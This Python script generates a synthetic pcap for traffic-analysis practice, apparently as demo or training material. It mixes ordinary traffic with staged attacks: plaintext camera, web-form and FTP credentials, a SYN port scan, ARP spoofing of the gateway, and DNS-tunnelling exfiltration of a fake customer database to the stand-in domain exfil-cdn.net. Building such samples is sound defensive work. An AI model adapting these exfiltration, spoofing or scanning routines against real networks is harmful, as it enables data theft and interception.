"""Generate a small demo capture (classic pcap, Ethernet) with a mix of
normal traffic and a few security-relevant events. No dependencies."""
import struct, random, base64, sys

random.seed(7)
pkts = []
t = 1764590400.0  # fixed start time

def mac(s): return bytes(int(x, 16) for x in s.split(':'))
def ip4(s): return bytes(int(x) for x in s.split('.'))

def csum(b):
    if len(b) % 2: b += b'\0'
    s = sum(struct.unpack('!%dH' % (len(b)//2), b))
    while s >> 16: s = (s & 0xffff) + (s >> 16)
    return (~s) & 0xffff

M = {
    'client': mac('3c:22:fb:12:a0:23'), 'gw': mac('00:1a:2b:3c:4d:01'),
    'cam': mac('b8:27:eb:44:10:0a'), 'ftp': mac('52:54:00:aa:20:14'),
    'evil': mac('de:ad:be:ef:66:66'), 'bcast': mac('ff:ff:ff:ff:ff:ff'),
}
IP = {'client': '192.168.1.23', 'gw': '192.168.1.1', 'cam': '192.168.1.10',
      'ftp': '192.168.1.20', 'evil': '192.168.1.66', 'dns': '1.1.1.1'}

def eth(dst, src, etype, payload):
    return dst + src + struct.pack('!H', etype) + payload

def ipv4(src, dst, proto, payload, ident=None):
    ident = ident if ident is not None else random.randint(0, 65535)
    hdr = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(payload), ident, 0x4000, 64, proto, 0, ip4(src), ip4(dst))
    hdr = hdr[:10] + struct.pack('!H', csum(hdr)) + hdr[12:]
    return hdr + payload

def tcp(src, dst, sp, dp, seq, ack, flags, data=b'', win=64240):
    off = 5 << 4
    hdr = struct.pack('!HHIIBBHHH', sp, dp, seq, ack, off, flags, win, 0, 0)
    pseudo = ip4(src) + ip4(dst) + struct.pack('!BBH', 0, 6, len(hdr) + len(data))
    c = csum(pseudo + hdr + data)
    hdr = hdr[:16] + struct.pack('!H', c) + hdr[18:]
    return hdr + data

def udp(src, dst, sp, dp, data):
    hdr = struct.pack('!HHHH', sp, dp, 8 + len(data), 0)
    pseudo = ip4(src) + ip4(dst) + struct.pack('!BBH', 0, 17, len(hdr) + len(data))
    c = csum(pseudo + hdr + data) or 0xffff
    return hdr[:6] + struct.pack('!H', c) + data

FIN, SYN, RST, PSH, ACK = 1, 2, 4, 8, 16

def add(frame, dt=0.01):
    global t
    t += dt
    pkts.append((t, frame))

def send_tcp(a, b, sp, dp, seq, ack, flags, data=b'', dt=0.01):
    ma, mb = M.get(a, M['gw']), M.get(b, M['gw'])
    add(eth(mb, ma, 0x0800, ipv4(IP[a], IP[b], 6, tcp(IP[a], IP[b], sp, dp, seq, ack, flags, data))), dt)

def session(a, b, sp, dp, exchanges, dt=0.02):
    """Handshake, then list of (direction, bytes), then FIN."""
    s, r = random.randint(1, 2**31), random.randint(1, 2**31)
    send_tcp(a, b, sp, dp, s, 0, SYN, dt=dt)
    send_tcp(b, a, dp, sp, r, s + 1, SYN | ACK, dt=dt)
    s += 1; r += 1
    send_tcp(a, b, sp, dp, s, r, ACK, dt=dt)
    for d, data in exchanges:
        if d == '>':
            send_tcp(a, b, sp, dp, s, r, PSH | ACK, data, dt=dt); s += len(data)
            send_tcp(b, a, dp, sp, r, s, ACK, dt=0.002)
        else:
            send_tcp(b, a, dp, sp, r, s, PSH | ACK, data, dt=dt); r += len(data)
            send_tcp(a, b, sp, dp, s, r, ACK, dt=0.002)
    send_tcp(a, b, sp, dp, s, r, FIN | ACK, dt=dt)
    send_tcp(b, a, dp, sp, r, s + 1, FIN | ACK, dt=dt)
    send_tcp(a, b, sp, dp, s + 1, r + 1, ACK, dt=dt)

def dns_name(n):
    return b''.join(bytes([len(p)]) + p.encode() for p in n.split('.')) + b'\0'

def dns(a, query, answer_ip=None, qtype=1, dt=0.05):
    tid = random.randint(0, 65535); sp = random.randint(40000, 60000)
    q = struct.pack('!HHHHHH', tid, 0x0100, 1, 0, 0, 0) + dns_name(query) + struct.pack('!HH', qtype, 1)
    add(eth(M['gw'], M[a], 0x0800, ipv4(IP[a], IP['dns'], 17, udp(IP[a], IP['dns'], sp, 53, q))), dt)
    if answer_ip is not None:
        ans = struct.pack('!HHHHHH', tid, 0x8180, 1, 1, 0, 0) + dns_name(query) + struct.pack('!HH', qtype, 1)
        if qtype == 1:
            ans += struct.pack('!HHHIH', 0xc00c, 1, 1, 300, 4) + ip4(answer_ip)
        else:  # TXT
            txt = answer_ip.encode()
            ans += struct.pack('!HHHIH', 0xc00c, 16, 1, 60, len(txt) + 1) + bytes([len(txt)]) + txt
        add(eth(M[a], M['gw'], 0x0800, ipv4(IP['dns'], IP[a], 17, udp(IP['dns'], IP[a], 53, sp, ans))), 0.018)

def arp(op, smac, sip, tmac, tip, dst, dt=0.05):
    p = struct.pack('!HHBBH', 1, 0x0800, 6, 4, op) + smac + ip4(sip) + tmac + ip4(tip)
    add(eth(dst, smac, 0x0806, p), dt)

def tls_client_hello(sni):
    name = sni.encode()
    sni_ext = struct.pack('!HHHBH', 0, len(name) + 5, len(name) + 3, 0, len(name)) + name
    exts = sni_ext + bytes.fromhex('000a00080006001d00170018') + bytes.fromhex('002b0003020304')
    body = (b'\x03\x03' + bytes(random.getrandbits(8) for _ in range(32)) + b'\x00'
            + struct.pack('!H', 4) + bytes.fromhex('13011302') + b'\x01\x00'
            + struct.pack('!H', len(exts)) + exts)
    hs = b'\x01' + len(body).to_bytes(3, 'big') + body
    return b'\x16\x03\x01' + struct.pack('!H', len(hs)) + hs

def icmp_echo(a, b, typ, ident, seq, dt=0.01):
    data = b'abcdefghijklmnopqrstuvwabcdefghi'
    h = struct.pack('!BBHHH', typ, 0, 0, ident, seq) + data
    h = h[:2] + struct.pack('!H', csum(h)) + h[4:]
    add(eth(M.get(b, M['gw']), M.get(a, M['gw']), 0x0800, ipv4(IP[a], IP[b], 1, h)), dt)

# ---- Scenario -------------------------------------------------------------
arp(1, M['client'], IP['client'], b'\0' * 6, IP['gw'], M['bcast'])
arp(2, M['gw'], IP['gw'], M['client'], IP['client'], M['client'], 0.002)

dns('client', 'www.chalmers.se', '129.16.71.10')
IP['web'] = '129.16.71.10'
session('client', 'web', 51522, 443, [('>', tls_client_hello('www.chalmers.se')),
                                      ('<', b'\x16\x03\x03\x00\x5a\x02' + bytes(89))])
dns('client', 'api.github.com', '140.82.121.6')
IP['gh'] = '140.82.121.6'
session('client', 'gh', 51530, 443, [('>', tls_client_hello('api.github.com')),
                                     ('<', b'\x16\x03\x03\x00\x5a\x02' + bytes(89))])

for i in range(4):
    icmp_echo('client', 'gw', 8, 0x1234, i + 1, 0.2)
    icmp_echo('gw', 'client', 0, 0x1234, i + 1, 0.003)

# Plaintext HTTP with Basic auth to the camera
auth = base64.b64encode(b'admin:camera123').decode()
session('client', 'cam', 51600, 80, [
    ('>', f'GET /snapshot.jpg HTTP/1.1\r\nHost: 192.168.1.10\r\nAuthorization: Basic {auth}\r\nUser-Agent: curl/8.5.0\r\n\r\n'.encode()),
    ('<', b'HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\nContent-Length: 12\r\n\r\n\xff\xd8\xff\xe0JFIF\x00\x01\x02\x03'),
])

# Login form over plain HTTP
form = b'username=mohan&password=letmein2026'
session('client', 'cam', 51610, 80, [
    ('>', b'POST /login HTTP/1.1\r\nHost: 192.168.1.10\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: '
     + str(len(form)).encode() + b'\r\n\r\n' + form),
    ('<', b'HTTP/1.1 302 Found\r\nLocation: /dashboard\r\nSet-Cookie: sid=9f8e7d6c\r\n\r\n'),
])

# FTP login
session('client', 'ftp', 51700, 21, [
    ('<', b'220 (vsFTPd 3.0.5)\r\n'),
    ('>', b'USER backup\r\n'), ('<', b'331 Please specify the password.\r\n'),
    ('>', b'PASS Summer2026!\r\n'), ('<', b'230 Login successful.\r\n'),
    ('>', b'QUIT\r\n'), ('<', b'221 Goodbye.\r\n'),
])

# Port scan from the attacker against the camera
open_ports = {22, 80, 554}
ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 554, 993, 995,
         1723, 3306, 3389, 5900, 8000, 8080, 8443, 8888, 9000, 9100, 10000, 49152]
random.shuffle(ports)
for p in ports:
    seq = random.randint(1, 2**31)
    send_tcp('evil', 'cam', 61234, p, seq, 0, SYN, dt=0.004)
    if p in open_ports:
        send_tcp('cam', 'evil', p, 61234, random.randint(1, 2**31), seq + 1, SYN | ACK, dt=0.001)
        send_tcp('evil', 'cam', 61234, p, seq + 1, 0, RST, dt=0.001)
    else:
        send_tcp('cam', 'evil', p, 61234, 0, seq + 1, RST | ACK, dt=0.001)

# ARP spoofing: attacker claims to be the gateway
for i in range(6):
    arp(2, M['evil'], IP['gw'], M['client'], IP['client'], M['client'], 0.5)
    if i == 2:
        arp(2, M['gw'], IP['gw'], M['client'], IP['client'], M['client'], 0.01)

# DNS tunnelling / exfiltration
secret = b'customer_db_dump: id,name,email,card_last4 ... ' * 6
chunks = base64.b32encode(secret).decode().rstrip('=').lower()
for i in range(0, min(len(chunks), 9 * 50), 50):
    dns('client', f'{chunks[i:i+50]}.{i//50}.x7.exfil-cdn.net', 'ok', qtype=16, dt=0.3)

dns('client', 'www.google.com', '142.250.74.36')

# ---- Write pcap -----------------------------------------------------------
out = sys.argv[1] if len(sys.argv) > 1 else 'samples/demo.pcap'
with open(out, 'wb') as f:
    f.write(struct.pack('<IHHiIII', 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1))
    for ts, fr in pkts:
        sec = int(ts); usec = int(round((ts - sec) * 1e6))
        f.write(struct.pack('<IIII', sec, usec, len(fr), len(fr)) + fr)
print(len(pkts), 'packets ->', out)
